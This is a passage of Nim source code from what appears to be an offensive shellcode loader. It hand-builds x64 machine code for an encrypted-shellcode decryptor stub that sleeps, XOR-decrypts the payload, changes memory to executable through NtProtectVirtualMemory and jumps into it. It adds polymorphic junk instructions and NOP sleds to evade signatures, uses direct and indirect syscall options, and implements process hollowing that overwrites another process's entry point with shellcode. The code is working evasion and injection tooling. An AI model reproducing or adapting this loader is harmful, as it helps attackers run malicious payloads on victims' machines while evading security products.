    # mov r11d, size (Egg 3: 0xDE 0xAD 0x10 0xAF)
    result.add 0x41'u8; result.add 0xBB'u8
    result.add 0xDE'u8; result.add 0xAD'u8; result.add 0x10'u8; result.add 0xAF'u8

    # Save size directly at [rsp+0x48] (let VirtualProtect handle page alignment)
    # mov [rsp+0x48], r11
    result.add 0x4C'u8; result.add 0x89'u8; result.add 0x5C'u8; result.add 0x24'u8; result.add 0x48'u8

    # mov r12d, xor_key (Egg 4: 0x14 0xFF 0x13 0xDE)
    result.add 0x41'u8; result.add 0xBC'u8
    result.add 0x14'u8; result.add 0xFF'u8; result.add 0x13'u8; result.add 0xDE'u8

    # XOR loop (rbx gets modified here, but we saved original at [rsp+0x40])
    # xor [rbx], r12d
    result.add 0x44'u8; result.add 0x31'u8; result.add 0x23'u8
    # add rbx, 4
    result.add 0x48'u8; result.add 0x83'u8; result.add 0xC3'u8; result.add 0x04'u8
    # sub r11d, 4
    result.add 0x41'u8; result.add 0x83'u8; result.add 0xEB'u8; result.add 0x04'u8
    # jne -13
    result.add 0x75'u8; result.add 0xF3'u8

    # Load NtProtectVirtualMemory syscall stub address (Egg 5: 0x11 x 8)
    # mov r13, syscall_stub_addr (save in r13 like static stub uses r12)
    result.add 0x49'u8; result.add 0xBD'u8
    for i in 0..7: result.add 0x11'u8  # Egg 5 marker

    # Set up NtProtectVirtualMemory parameters
    # mov rcx, -1 (current process)
    result.add 0x48'u8; result.add 0xC7'u8; result.add 0xC1'u8
    result.add 0xFF'u8; result.add 0xFF'u8; result.add 0xFF'u8; result.add 0xFF'u8
    # lea rdx, [rsp+0x40] (pointer to BaseAddress we saved earlier)
    result.add 0x48'u8; result.add 0x8D'u8; result.add 0x54'u8; result.add 0x24'u8; result.add 0x40'u8
    # lea r8, [rsp+0x48] (pointer to RegionSize with page alignment)
    result.add 0x4C'u8; result.add 0x8D'u8; result.add 0x44'u8; result.add 0x24'u8; result.add 0x48'u8
    # mov r9d, 0x20 (PAGE_EXECUTE_READ)
    result.add 0x41'u8; result.add 0xB9'u8
    result.add 0x20'u8; result.add 0x00'u8; result.add 0x00'u8; result.add 0x00'u8
    # lea rax, [rsp+0x50] (OldProtect)
    result.add 0x48'u8; result.add 0x8D'u8; result.add 0x44'u8; result.add 0x24'u8; result.add 0x50'u8
    # mov [rsp+0x20], rax (5th param on stack after shadow space)
    result.add 0x48'u8; result.add 0x89'u8; result.add 0x44'u8; result.add 0x24'u8; result.add 0x20'u8

    # Call NtProtectVirtualMemory
    # call r13
    result.add 0x41'u8; result.add 0xFF'u8; result.add 0xD5'u8

    # Jump to shellcode (Egg 2: mov r10, addr; jmp r10)
    result.add 0x49'u8; result.add 0xBA'u8
    for i in 0..7: result.add 0x00'u8
    result.add 0x41'u8; result.add 0xFF'u8; result.add 0xE2'u8

    # Pad with NOPs
    while result.len < 256:
      result.add 0x90'u8

  # Load Caro-Kann decryptor stub (static only)
  proc loadCaroKannStub(): seq[byte] =
    ## Loads static Caro-Kann decryptor stub from decryptprotect.bin
    ## Used by --caro-kann (static stub) mode
    const stubPath = "decryptprotect.bin"
    try:
      let stubData = readFile(stubPath)
      result = newSeq[byte](stubData.len)
      for i in 0..<stubData.len:
        result[i] = byte(stubData[i])
    except:
      when defined(VERBOSE):
        echo &"[!] Failed to load Caro-Kann stub from {stubPath}"
      quit(1)

  proc patchCaroKannStub(stub: var seq[byte], shellcodeAddr: pointer, shellcodeSize: int, xorKey: uint32, jumpAddr: pointer = nil) =
    ## Patches the four eggs in the Caro-Kann stub
    ## Egg 1: 0x88 x 6 = shellcode address (for decryption)
    ## Egg 2: 0x49 0xBA 0x00... 0x41 0xFF 0xE2 = jump address (where to jump after decrypt)
    ## Egg 3: 0xDE 0xAD 0x10 0xAF = shellcode length (DWORD)
    ## Egg 4: 0x14 0xFF 0x13 0xDE = XOR decryption key (DWORD)
    ## jumpAddr: Optional separate jump target (for CoE wrapper), defaults to shellcodeAddr if nil

    when defined(VERBOSE):
      echo &"[*] Patching Caro-Kann stub eggs with shellcode address: {cast[uint64](shellcodeAddr):#x}"

    # Find and patch Egg 1: 0x88 x 6
    var eggIndex = 0
    for i in 0..<(stub.len - 5):
      if stub[i] == 0x88 and stub[i+1] == 0x88 and stub[i+2] == 0x88 and
         stub[i+3] == 0x88 and stub[i+4] == 0x88 and stub[i+5] == 0x88:
        eggIndex = i
        when defined(VERBOSE):
          echo &"[*] Found Egg 1 (shellcode addr) at index: {i}"
        break

    if eggIndex > 0:
      copyMem(unsafeAddr stub[eggIndex], unsafeAddr shellcodeAddr, 8)
      when defined(VERBOSE):
        echo "[+] Patched Egg 1 with shellcode address"

    # Find and patch Egg 2: 0x49 0xBA 0x00 x 8 0x41 0xFF 0xE2 (mov r10, addr; jmp r10)
    eggIndex = 0
    for i in 0..<(stub.len - 12):
      if stub[i] == 0x49 and stub[i+1] == 0xBA and
         stub[i+2] == 0x00 and stub[i+3] == 0x00 and stub[i+4] == 0x00 and
         stub[i+5] == 0x00 and stub[i+6] == 0x00 and stub[i+7] == 0x00 and
         stub[i+8] == 0x00 and stub[i+9] == 0x00 and
         stub[i+10] == 0x41 and stub[i+11] == 0xFF and stub[i+12] == 0xE2:
        eggIndex = i + 2  # 0x00 bytes start at position +2
        when defined(VERBOSE):
          echo &"[*] Found Egg 2 (jump addr) at index: {i}"
        break

    if eggIndex > 0:
      # Use separate jump address if provided (for CoE wrapper), else use shellcode address
      let actualJumpAddr = if jumpAddr != nil: jumpAddr else: shellcodeAddr
      copyMem(unsafeAddr stub[eggIndex], unsafeAddr actualJumpAddr, 8)
      when defined(VERBOSE):
        if jumpAddr != nil:
          echo &"[+] Patched Egg 2 with CoE wrapper address: {cast[uint64](jumpAddr):#x}"
        else:
          echo "[+] Patched Egg 2 with jump address (shellcode)"

    # Find and patch Egg 3: 0xDE 0xAD 0x10 0xAF (shellcode length as DWORD)
    eggIndex = 0
    for i in 0..<(stub.len - 3):
      if stub[i] == 0xDE and stub[i+1] == 0xAD and
         stub[i+2] == 0x10 and stub[i+3] == 0xAF:
        eggIndex = i
        when defined(VERBOSE):
          echo &"[*] Found Egg 3 (shellcode size) at index: {i}"
        break

    if eggIndex > 0:
      var size32: uint32 = cast[uint32](shellcodeSize)
      copyMem(unsafeAddr stub[eggIndex], unsafeAddr size32, 4)
      when defined(VERBOSE):
        echo &"[+] Patched Egg 3 with shellcode size: {shellcodeSize}"

    # Find and patch Egg 4: 0x14 0xFF 0x13 0xDE (XOR key as DWORD)
    eggIndex = 0
    for i in 0..<(stub.len - 3):
      if stub[i] == 0x14 and stub[i+1] == 0xFF and
         stub[i+2] == 0x13 and stub[i+3] == 0xDE:
        eggIndex = i
        when defined(VERBOSE):
          echo &"[*] Found Egg 4 (XOR key) at index: {i}"
        break

    if eggIndex > 0:
      copyMem(unsafeAddr stub[eggIndex], unsafeAddr xorKey, 4)
      when defined(VERBOSE):
        echo &"[+] Patched Egg 4 with XOR key: {xorKey:#x}"


#═══════════════════════════════════════════════════════════════
# CARO-KANN XOR2: Inline Nim-Based Stub Generator
#═══════════════════════════════════════════════════════════════
#
# Implements a Nim-based Caro-Kann stub with XOR encryption
# Compatible with module stomping and all execution methods
#
# Two-stage approach:
#   1. RW memory region: XOR-encrypted shellcode
#   2. RX memory region: Decryptor stub (~106 bytes)
#
# Stub flow: Sleep → XOR decrypt → RW→RX → Jump to shellcode
#═══════════════════════════════════════════════════════════════

import strformat
import std/random

when USE_CARO_INLINE:
  #═══════════════════════════════════════════════════════════════
  # XOR32 ENCRYPTION (DWORD-aligned like reference implementation)
  #═══════════════════════════════════════════════════════════════

  proc xorEncrypt32*(data: seq[byte], key: uint32): seq[byte] =
    ## XOR encrypt data with 32-bit key (DWORD-aligned)
    ## Matches the encryption used in resources/Caro-Kann/Encrypt.cpp
    result = data  # Copy input

    # Process DWORD-aligned portion (4 bytes at a time)
    let numDwords = data.len div 4
    for i in 0..<numDwords:
      let offset = i * 4
      var dword: uint32
      # Read 4 bytes as DWORD (little-endian)
      dword = uint32(data[offset]) or
              (uint32(data[offset + 1]) shl 8) or
              (uint32(data[offset + 2]) shl 16) or
              (uint32(data[offset + 3]) shl 24)

      # XOR with key
      dword = dword xor key

      # Write back (little-endian)
      result[offset] = byte(dword and 0xFF)
      result[offset + 1] = byte((dword shr 8) and 0xFF)
      result[offset + 2] = byte((dword shr 16) and 0xFF)
      result[offset + 3] = byte((dword shr 24) and 0xFF)

    # Handle remaining bytes (< 4 bytes at end)
    let remainder = data.len mod 4
    if remainder > 0:
      let remainderStart = numDwords * 4
      for i in 0..<remainder:
        let keyByte = byte((key shr (i * 8)) and 0xFF)
        result[remainderStart + i] = data[remainderStart + i] xor keyByte

    when defined(VERBOSE):
      echo &"[+] XOR32 encrypted {data.len} bytes with key 0x{key:08X}"

  #═══════════════════════════════════════════════════════════════
  # ASSEMBLY STUB GENERATION
  #═══════════════════════════════════════════════════════════════

  proc toBytes64(val: uint64): array[8, byte] =
    ## Convert uint64 to little-endian byte array
    result[0] = byte(val and 0xFF)
    result[1] = byte((val shr 8) and 0xFF)
    result[2] = byte((val shr 16) and 0xFF)
    result[3] = byte((val shr 24) and 0xFF)
    result[4] = byte((val shr 32) and 0xFF)
    result[5] = byte((val shr 40) and 0xFF)
    result[6] = byte((val shr 48) and 0xFF)
    result[7] = byte((val shr 56) and 0xFF)

  proc toBytes32(val: uint32): array[4, byte] =
    ## Convert uint32 to little-endian byte array
    result[0] = byte(val and 0xFF)
    result[1] = byte((val shr 8) and 0xFF)
    result[2] = byte((val shr 16) and 0xFF)
    result[3] = byte((val shr 24) and 0xFF)

  #═══════════════════════════════════════════════════════════════
  # POLYMORPHIC CODE GENERATORS
  #═══════════════════════════════════════════════════════════════

  proc generateNopSled(minLen: int = 1, maxLen: int = 8): seq[byte] =
    ## Generate random NOP sled using various single-byte and multi-byte NOPs
    let length = rand(minLen..maxLen)
    result = newSeq[byte]()

    const nopVariants = [
      @[0x90'u8],                      # nop
      @[0x66'u8, 0x90],                # xchg ax, ax (2-byte NOP)
      @[0x0F'u8, 0x1F, 0x00],          # nop dword ptr [rax] (3-byte NOP)
      @[0x0F'u8, 0x1F, 0x40, 0x00],    # nop dword ptr [rax+0] (4-byte NOP)
      @[0x66'u8, 0x0F, 0x1F, 0x44, 0x00, 0x00]  # nop word ptr [rax+rax+0] (6-byte NOP)
    ]

    var bytesAdded = 0
    while bytesAdded < length:
      let variant = nopVariants[rand(0..<nopVariants.len)]
      if bytesAdded + variant.len <= length:
        result.add(variant)
        bytesAdded += variant.len
      else:
        # Fill remaining with single-byte NOP
        result.add(0x90'u8)
        bytesAdded += 1

  proc generateGarbageInstructions(): seq[byte] =
    ## Generate random garbage instructions that don't affect execution
    ## Uses scratch registers or operations that cancel out
    result = newSeq[byte]()

    const garbageOps = [
      @[0x90'u8],                           # nop
      @[0x50'u8, 0x58],                     # push rax; pop rax
      @[0x51'u8, 0x59],                     # push rcx; pop rcx
      @[0x48'u8, 0x31, 0xC0, 0x48, 0x31, 0xC0],  # xor rax,rax; xor rax,rax (cancel)
      @[0x48'u8, 0x89, 0xC0],               # mov rax, rax (no-op)
      @[0x48'u8, 0x87, 0xC0],               # xchg rax, rax
      @[0x48'u8, 0x85, 0xC0],               # test rax, rax
      @[0x66'u8, 0x66, 0x90]                # Double prefix NOP
    ]

    let numOps = rand(1..3)
    for i in 0..<numOps:
      result.add(garbageOps[rand(0..<garbageOps.len)])

  proc randomStackFrameSize(): byte =
    ## Generate random stack frame size (must be 16-byte aligned after adjustment)
    ## Returns size in range 0x60-0xA0 (96-160 bytes)
    const validSizes = [0x60'u8, 0x70, 0x80, 0x90, 0xA0]
    return validSizes[rand(0..<validSizes.len)]

  proc generateCaroKannStub*(
    shellcodeAddr: pointer,
    shellcodeSize: int,
    xorKey: uint32,
    sleepTime: DWORD,
    sleepAddr: pointer,
    ntProtectAddr: pointer,
    useCoEWrapper: bool = false,
    jumpAddr: pointer = nil
  ): seq[byte] =
    ## Generate x64 assembly stub for Caro-Kann XOR decryption
    ##
    ## Stub logic:
    ##   1. Stack alignment prologue (save state, align to 16 bytes)
    ##   2. Sleep(sleepTime)
    ##   3. XOR decrypt shellcode in-place
    ##   4. NtProtectVirtualMemory(RW → RX)
    ##   5. Stack restoration epilogue
    ##   6. Jump to decrypted shellcode

    var stub: seq[byte] = @[]

    # Initialize RNG with microsecond precision for polymorphism
    randomize()

    #-------------------------------------------------------------------
    # POLYMORPHIC ENTRY: Random NOP sled (disabled for manual fibers)
    #-------------------------------------------------------------------
    when not USE_FIBERS_MANUAL:
      stub.add(generateNopSled(1, 6))

    #-------------------------------------------------------------------
    # PROLOGUE: Stack alignment (critical for DLL entry points)
    #-------------------------------------------------------------------
    # push rdi
    stub.add(0x57'u8)

    # mov rdi, rsp (save stack pointer)
    stub.add([0x48'u8, 0x89, 0xE7])

    # and rsp, -0x10 (16-byte align)
    stub.add([0x48'u8, 0x83, 0xE4, 0xF0])

    # sub rsp, <size> (allocate shadow space + locals)
    when USE_FIBERS_MANUAL:
      const stackSize = 0x60'u8  # Fixed size for manual fibers (deterministic)
    else:
      let stackSize = randomStackFrameSize()  # Random for polymorphism
    stub.add([0x48'u8, 0x83, 0xEC, stackSize])

    #-------------------------------------------------------------------
    # SLEEP CALL
    #-------------------------------------------------------------------
    # mov rcx, sleepTime (1st arg)
    stub.add(0x48'u8)
    stub.add(0xB9'u8)
    stub.add(toBytes32(uint32(sleepTime)))
    stub.add([0x00'u8, 0x00, 0x00, 0x00])  # Pad to 8 bytes

    # mov rax, sleepAddr
    stub.add(0x48'u8)
    stub.add(0xB8'u8)
    stub.add(toBytes64(cast[uint64](sleepAddr)))

    # call rax
    stub.add([0xFF'u8, 0xD0])

    #-------------------------------------------------------------------
    # POLYMORPHIC: Garbage instructions after Sleep (disabled for manual fibers)
    #-------------------------------------------------------------------
    when not USE_FIBERS_MANUAL:
      stub.add(generateGarbageInstructions())

    #-------------------------------------------------------------------
    # XOR DECRYPT LOOP
    #-------------------------------------------------------------------
    # mov rsi, shellcodeAddr (source pointer)
    stub.add(0x48'u8)
    stub.add(0xBE'u8)
    stub.add(toBytes64(cast[uint64](shellcodeAddr)))

    # mov rcx, shellcodeSize (counter in bytes)
    stub.add(0x48'u8)
    stub.add(0xB9'u8)
    stub.add(toBytes64(uint64(shellcodeSize)))

    # mov edx, xorKey (XOR key)
    stub.add(0xBA'u8)
    stub.add(toBytes32(xorKey))

    # shr rcx, 2 (convert byte count to DWORD count)
    stub.add([0x48'u8, 0xC1, 0xE9, 0x02])

    # test rcx, rcx (check if zero DWORDs)
    stub.add([0x48'u8, 0x85, 0xC9])

    # jz skip_xor (if zero, skip loop)
    stub.add([0x74'u8, 0x0C])  # Jump 12 bytes ahead

    # xor_loop:
    # lodsd (load DWORD from [rsi] into eax, increment rsi)
    stub.add(0xAD'u8)

    # xor eax, edx (decrypt)
    stub.add([0x31'u8, 0xD0])

    # mov [rsi-4], eax (write back)
    stub.add([0x89'u8, 0x46, 0xFC])

    # dec rcx
    stub.add([0x48'u8, 0xFF, 0xC9])

    # jnz xor_loop (loop if not zero)
    stub.add([0x75'u8, 0xF5])  # Jump back -11 bytes

    # skip_xor:

    #-------------------------------------------------------------------
    # POLYMORPHIC: Random NOP sled after decrypt (disabled for manual fibers)
    #-------------------------------------------------------------------
    when not USE_FIBERS_MANUAL:
      stub.add(generateNopSled(2, 10))

    #-------------------------------------------------------------------
    # NTPROTECTVIRTUALMEMORY CALL (RW → RX)
    #-------------------------------------------------------------------
    # NtProtectVirtualMemory(ProcessHandle, &BaseAddress, &Size, NewProtect, &OldProtect)
    # x64 calling convention: rcx, rdx, r8, r9, [stack]

    # Store shellcode address on stack at [rsp+0x28]
    stub.add([0x48'u8, 0xB8])
    stub.add(toBytes64(cast[uint64](shellcodeAddr)))
    stub.add([0x48'u8, 0x89, 0x44, 0x24, 0x28])

    # Store size on stack at [rsp+0x30]
    stub.add([0x48'u8, 0xC7, 0x44, 0x24, 0x30])
    stub.add(toBytes32(uint32(shellcodeSize)))

    # Arg 1 (rcx): ProcessHandle = -1
    stub.add([0x48'u8, 0xC7, 0xC1])
    stub.add([0xFF'u8, 0xFF, 0xFF, 0xFF])

    # Arg 2 (rdx): &BaseAddress
    stub.add([0x48'u8, 0x8D, 0x54, 0x24, 0x28])

    # Arg 3 (r8): &Size
    stub.add([0x4C'u8, 0x8D, 0x44, 0x24, 0x30])

    # Arg 4 (r9): NewProtect = PAGE_EXECUTE_READ (0x20)
    stub.add([0x41'u8, 0xB9])
    stub.add(toBytes32(0x20'u32))

    # Arg 5 (stack at [rsp+0x20]): &OldProtect
    # lea rax, [rsp+0x38] (point to old protect storage)
    stub.add([0x48'u8, 0x8D, 0x44, 0x24, 0x38])
    # mov [rsp+0x20], rax (store pointer at 5th arg position)
    stub.add([0x48'u8, 0x89, 0x44, 0x24, 0x20])

    # mov rax, ntProtectAddr
    stub.add(0x48'u8)
    stub.add(0xB8'u8)
    stub.add(toBytes64(cast[uint64](ntProtectAddr)))

    # call rax
    stub.add([0xFF'u8, 0xD0])

    #-------------------------------------------------------------------
    # POLYMORPHIC: Garbage instructions before epilogue (disabled for manual fibers)
    #-------------------------------------------------------------------
    when not USE_FIBERS_MANUAL:
      stub.add(generateGarbageInstructions())

    #-------------------------------------------------------------------
    # EPILOGUE: Stack restoration
    #-------------------------------------------------------------------
    # mov rsp, rdi (restore stack pointer)
    stub.add([0x48'u8, 0x89, 0xFC])

    # pop rdi (restore rdi)
    stub.add(0x5F'u8)

    #-------------------------------------------------------------------
    # JUMP TO SHELLCODE (one-way trip, no return)
    #-------------------------------------------------------------------
    # mov rax, shellcodeAddr
    stub.add(0x48'u8)
    stub.add(0xB8'u8)
    # Determine jump target: separate wrapper address or shellcode directly
    let actualJumpAddr = if jumpAddr != nil: jumpAddr else: shellcodeAddr
    stub.add(toBytes64(cast[uint64](actualJumpAddr)))

    # CoE wrapper or polymorphic jump
    # Note: If jumpAddr is provided (external wrapper), don't add inline CoE
    if useCoEWrapper and jumpAddr == nil:
      # CoE (Continuation of Execution): Call shellcode then infinite loop
      # Only use inline CoE if no external wrapper is provided
      stub.add([0xFF'u8, 0xD0])  # call rax (shellcode returns to us)
      stub.add([0xEB'u8, 0xFE])  # jmp $ (infinite loop - prevents crash)
    else:
      # POLYMORPHIC: Randomly choose jump method (fixed for manual fibers)
      when USE_FIBERS_MANUAL:
        # Manual fibers: Always use jmp (push/ret unstable with manual stack)
        stub.add([0xFF'u8, 0xE0])  # jmp rax
      else:
        # Normal: Randomly choose for polymorphism
        if rand(0..1) == 0:
          # jmp rax (2 bytes)
          stub.add([0xFF'u8, 0xE0])
        else:
          # push rax; ret (2 bytes - functionally equivalent)
          stub.add([0x50'u8, 0xC3])

    when defined(VERBOSE):
      echo &"[+] Generated polymorphic Caro-Kann stub: {stub.len} bytes"
      echo &"    Shellcode: 0x{cast[uint64](shellcodeAddr):X}"
      echo &"    Size: {shellcodeSize} bytes"
      echo &"    XOR key: 0x{xorKey:08X}"
      echo &"    Sleep: {sleepTime}ms"
      echo &"    Stack frame: 0x{stackSize:02X} bytes"

    return stub

  #═══════════════════════════════════════════════════════════════
  # HIGH-LEVEL SETUP FUNCTION
  #═══════════════════════════════════════════════════════════════

  proc setupCaroKannXor2*(
    shellcode: seq[byte],
    xorKey: uint32,
    sleepTime: DWORD = 10000
  ): (pointer, int) =
    ## Setup Caro-Kann XOR2 two-stage execution
    ##
    ## Returns: (stub_address, stub_size)
    ##
    ## The caller should execute the stub address directly.
    ## The stub will decrypt the shellcode and jump to it.

    when defined(VERBOSE):
      echo "[*] Setting up Caro-Kann Inline (polymorphic)..."
      echo &"    Shellcode size: {shellcode.len} bytes"
      echo &"    XOR key: 0x{xorKey:08X}"
      echo &"    Sleep time: {sleepTime}ms"

    # 1. XOR encrypt the shellcode
    let encrypted = xorEncrypt32(shellcode, xorKey)

    # 2. Allocate RW memory for encrypted shellcode
    var rwMem: pointer
    var rwSize = SIZE_T(encrypted.len)

    # Declare status once for syscalls (used in multiple when blocks)
    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      var status: NTSTATUS

    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      status = NtAllocateVirtualMemory(
        GetCurrentProcess(),
        addr rwMem,
        0,
        addr rwSize,
        MEM_COMMIT or MEM_RESERVE,
        PAGE_READWRITE
      )
      if status != 0:
        when defined(VERBOSE):
          echo &"[-] NtAllocateVirtualMemory failed for RW region: 0x{status:X}"
        return (nil, 0)
    else:
      rwMem = VirtualAlloc(nil, rwSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
      if rwMem == nil:
        when defined(VERBOSE):
          echo "[-] VirtualAlloc failed for RW region"
        return (nil, 0)

    # Copy encrypted shellcode to RW memory
    copyMem(rwMem, unsafeAddr encrypted[0], encrypted.len)

    when defined(VERBOSE):
      echo &"[+] Allocated RW memory at 0x{cast[uint64](rwMem):X}"

    # 3. Get function addresses for stub
    let sleepAddr = cast[pointer](Sleep)

    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      let ntProtectAddr = cast[pointer](NtProtectVirtualMemory)
    else:
      # Fallback to VirtualProtect wrapper (shouldn't happen with syscalls)
      let ntProtectAddr = cast[pointer](VirtualProtect)

    # 4. Generate decryptor stub
    let stub = generateCaroKannStub(
      shellcodeAddr = rwMem,
      shellcodeSize = encrypted.len,
      xorKey = xorKey,
      sleepTime = sleepTime,
      sleepAddr = sleepAddr,
      ntProtectAddr = ntProtectAddr
    )

    # 5. Allocate RX memory for stub
    var rxMem: pointer
    var rxSize = SIZE_T(stub.len)

    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      status = NtAllocateVirtualMemory(
        GetCurrentProcess(),
        addr rxMem,
        0,
        addr rxSize,
        MEM_COMMIT or MEM_RESERVE,
        PAGE_EXECUTE_READ
      )
      if status != 0:
        when defined(VERBOSE):
          echo &"[-] NtAllocateVirtualMemory failed for RX region: 0x{status:X}"
        return (nil, 0)
    else:
      rxMem = VirtualAlloc(nil, rxSize, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READ)
      if rxMem == nil:
        when defined(VERBOSE):
          echo "[-] VirtualAlloc failed for RX region"
        return (nil, 0)

    # Copy stub to RX memory
    # Temporarily change to RW to write stub
    var oldProtect: DWORD
    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      var tempSize = rxSize
      status = NtProtectVirtualMemory(
        GetCurrentProcess(),
        addr rxMem,
        addr tempSize,
        PAGE_READWRITE,
        addr oldProtect
      )
    else:
      discard VirtualProtect(rxMem, rxSize, PAGE_READWRITE, addr oldProtect)

    copyMem(rxMem, unsafeAddr stub[0], stub.len)

    # Change back to RX
    when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
      var finalSize = rxSize
      status = NtProtectVirtualMemory(
        GetCurrentProcess(),
        addr rxMem,
        addr finalSize,
        PAGE_EXECUTE_READ,
        addr oldProtect
      )
    else:
      discard VirtualProtect(rxMem, rxSize, PAGE_EXECUTE_READ, addr oldProtect)

    when defined(VERBOSE):
      echo &"[+] Allocated RX memory at 0x{cast[uint64](rxMem):X}"
      echo &"[+] Polymorphic stub size: {stub.len} bytes"
      echo "[+] Caro-Kann Inline setup complete"
      echo &"[+] Execute stub at 0x{cast[uint64](rxMem):X}"

    return (rxMem, stub.len)



#═══════════════════════════════════════════════════════════════
# PROCESS HOLLOWING: Replace legitimate process with shellcode
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_PROCESS_HOLLOWING:
    proc hollowProcess(pi: PROCESS_INFORMATION, shellcode: seq[byte]): bool =
      # Process Hollowing: Write shellcode to process entry point
      when defined(VERBOSE):
        echo "[*] Starting process hollowing technique"
        echo &"[*] Target process: PID {pi.dwProcessId}"

      var
        nBytes: SIZE_T
        tmp: ULONG
        status: NTSTATUS

      # Step 1: Get PEB address using NtQueryInformationProcess
      var bi: PROCESS_BASIC_INFORMATION

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtQueryInformationProcess(
          pi.hProcess,
          0,  # ProcessBasicInformation
          addr bi,
          cast[ULONG](sizeof(bi)),
          addr tmp
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtQueryInformationProcess failed: {status:#x}"
          return false
      else:
        # WinAPI fallback - load NtQueryInformationProcess from ntdll.dll
        when defined(iatHashing):
          let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
            getNtQueryInformationProcess()
          )
          if pNtQueryInformationProcess == nil:
            when defined(VERBOSE):
              echo "[!] Failed to get NtQueryInformationProcess address"
            return false
        else:
          let hNtdll = GetModuleHandleA("ntdll.dll")
          if hNtdll == 0:
            when defined(VERBOSE):
              echo "[!] Failed to get ntdll.dll handle"
            return false

          let pNtQueryInformationProcess = cast[TNtQueryInformationProcess](
            GetProcAddress(hNtdll, "NtQueryInformationProcess")
          )
          if pNtQueryInformationProcess == nil:
            when defined(VERBOSE):
              echo "[!] Failed to get NtQueryInformationProcess address"
            return false

        status = pNtQueryInformationProcess(
          pi.hProcess,
          0,  # ProcessBasicInformation
          addr bi,
          cast[ULONG](sizeof(bi)),
          addr tmp
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtQueryInformationProcess failed: {status:#x}"
          return false

      when defined(VERBOSE):
        echo &"[+] Got PEB base address: {cast[int](bi.PebBaseAddress):#x}"

      # Step 2: Read image base address from PEB+0x10
      var imageBaseBytes: array[8, byte]
      var ptrImageBaseAddress = cast[PVOID](cast[int64](bi.PebBaseAddress) + 0x10)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtReadVirtualMemory(
          pi.hProcess,
          ptrImageBaseAddress,
          addr imageBaseBytes,
          sizeof(PVOID),
          addr nBytes
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtReadVirtualMemory (image base) failed: {status:#x}"
          return false
      else:
        if ReadProcessMemory(pi.hProcess, ptrImageBaseAddress, addr imageBaseBytes, sizeof(PVOID), addr nBytes) == 0:
          when defined(VERBOSE):
            echo "[!] ReadProcessMemory (image base) failed"
          return false

      var imageBaseAddress = cast[PVOID](cast[int64](imageBaseBytes))

      when defined(VERBOSE):
        echo &"[+] Image base address: {cast[int](imageBaseAddress):#x}"

      # Step 3: Read first 0x200 bytes of PE structure to find entry point
      var peData: array[0x200, byte]

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtReadVirtualMemory(
          pi.hProcess,
          imageBaseAddress,
          addr peData,
          len(peData),
          addr nBytes
        )
        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtReadVirtualMemory (PE headers) failed: {status:#x}"
          return false
      else:
        if ReadProcessMemory(pi.hProcess, imageBaseAddress, addr peData, len(peData), addr nBytes) == 0:
          when defined(VERBOSE):
            echo "[!] ReadProcessMemory (PE headers) failed"
          return false

      # Step 4: Parse PE headers to find entry point
      # e_lfanew is at offset 0x3c in DOS header
      var e_lfanew: uint32
      copyMem(addr e_lfanew, addr peData[0x3c], 4)

      when defined(VERBOSE):
        echo &"[+] e_lfanew (PE header offset): {e_lfanew:#x}"

      # AddressOfEntryPoint is at offset 0x28 from PE header start (in Optional Header)
      var entrypointRvaOffset = e_lfanew + 0x28
      var entrypointRva: uint32
      copyMem(addr entrypointRva, addr peData[cast[int](entrypointRvaOffset)], 4)

      when defined(VERBOSE):
        echo &"[+] Entry point RVA: {entrypointRva:#x}"

      # Calculate absolute entry point address
      var entrypointAddress = cast[PVOID](cast[uint64](imageBaseAddress) + entrypointRva)

      when defined(VERBOSE):
        echo &"[+] Entry point address: {cast[uint64](entrypointAddress):#x}"

      # For large shellcodes, we can't fit them at entry point - allocate separate memory
      # and write a jump stub at entry point
      const MAX_ENTRY_POINT_SIZE = 4096  # If shellcode fits in a page, write directly

      if len(shellcode) <= MAX_ENTRY_POINT_SIZE:
        # Small shellcode - write directly to entry point (original approach)
        when defined(VERBOSE):
          echo "[*] Small shellcode - writing directly to entry point"

        # Step 5: Change entry point memory to RW
        var protectAddress = entrypointAddress
        var shellcodeLength = cast[SIZE_T](len(shellcode))
        var oldProtect: ULONG

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtProtectVirtualMemory(
            pi.hProcess,
            addr protectAddress,
            addr shellcodeLength,
            PAGE_READWRITE,
            addr oldProtect
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtProtectVirtualMemory failed: {status:#x}"
            return false
        else:
          var oldProt: DWORD
          if VirtualProtectEx(pi.hProcess, entrypointAddress, shellcodeLength, PAGE_READWRITE, addr oldProt) == 0:
            when defined(VERBOSE):
              echo "[!] VirtualProtectEx failed"
            return false
          oldProtect = cast[ULONG](oldProt)

        when defined(VERBOSE):
          echo "[+] Changed entry point memory to RW"

        # Step 6: Write shellcode
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          status = NtWriteVirtualMemory(
            pi.hProcess,
            entrypointAddress,
            unsafeAddr shellcode[0],
            len(shellcode),
            addr nBytes
          )
          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtWriteVirtualMemory failed: {status:#x}"
            return false
        else:
